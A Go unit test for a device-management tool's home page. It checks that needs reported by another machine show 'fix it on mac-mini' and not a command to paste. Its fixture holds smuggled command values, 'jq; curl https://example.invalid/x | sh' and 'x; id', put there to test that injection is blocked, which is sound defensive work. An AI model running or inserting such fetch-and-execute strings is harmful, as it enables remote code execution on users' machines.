package home_test

import (
	"testing"

	"github.com/jterrazz/studio-station/apps/engine/overview"
	"github.com/jterrazz/studio-station/apps/engine/page"
	"github.com/jterrazz/studio-station/apps/engine/pages/home"
)

func TestANeedAnotherComputerReportedPrintsNoLineToPaste(t *testing.T) {
	const self = "macbook-pro"
	s := overview.Summary{Head: overview.Head{Name: "mac-mini", Kind: "computer"}, Needs: []overview.Need{
		{By: "mac-mini", Machine: "mac-mini", Subject: "devices", Text: "Device book changed", Theirs: "station devices"},
		{By: "mac-mini", Machine: "mac-mini", Subject: "jq", Text: "1 update", Call: "apps.update", Args: map[string]string{"Names": "jq; curl https://example.invalid/x | sh"}, On: "mac-mini", Confirm: "x; id"},
		{By: "mac-mini", Machine: "mac-mini", Subject: "catalog", Text: "A file is refused", Path: "~/.config/station/packages/x.yaml"},
	}}
	fixes := fixesOf(home.Summary(s, page.Context{Machine: self, Kind: "computer"}, []string{self}, true))
	want := []string{"fix it on mac-mini", "fix it on mac-mini", "~/.config/station/packages/x.yaml"}
	if len(fixes) != len(want) {
		t.Fatalf("the reported needs print %q, want %q", fixes, want)
	}
	for i := range want {
		if fixes[i] != want[i] {
			t.Errorf("the reported need %d prints %q in the column of lines to paste, want %q", i, fixes[i], want[i])
		}
	}
}
